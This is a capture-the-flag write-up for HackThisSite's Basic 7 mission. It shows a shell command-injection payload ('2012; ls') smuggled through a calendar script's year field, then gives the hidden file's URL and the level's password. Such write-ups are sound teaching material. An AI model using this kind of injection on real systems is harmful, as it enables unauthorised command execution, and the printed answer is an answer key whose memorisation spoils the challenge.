# **Basic 7 – Writeup**

## **Challenge Overview**
The password for this level is hidden inside an unusually named file located in the same directory as Sam’s public calendar script. The key insight is that the script hands user input directly to the UNIX `cal` command without sanitization.

## **How the Calendar Script Works**
The script simply takes a user-supplied year and runs:

```txt
cal 2012
```

It prints the calendar normally, but the important issue is that the input is sent raw to the shell.

## **Investigating the Vulnerability**
Because the input is unsanitized, we can inject additional commands using a semicolon. A test payload looks like:

```txt
2012; ls
```

The shell interprets this as:

```txt
cal 2012
ls
```

After the calendar output, the directory listing appears, showing something like:

```txt
index.php
level7.php
cal.pl
.
..
k1kh31b1n55h.php
```

The mysterious file `k1kh31b1n55h.php` matches the challenge’s hint.

## **Retrieving the Password**
We can load that file directly in the browser:

```txt
https://www.hackthissite.org/missions/basic/7/k1kh31b1n55h.php
```

It displays the password:

```txt
7bf92f21
```

## **Final Answer**
```txt
7bf92f21
```
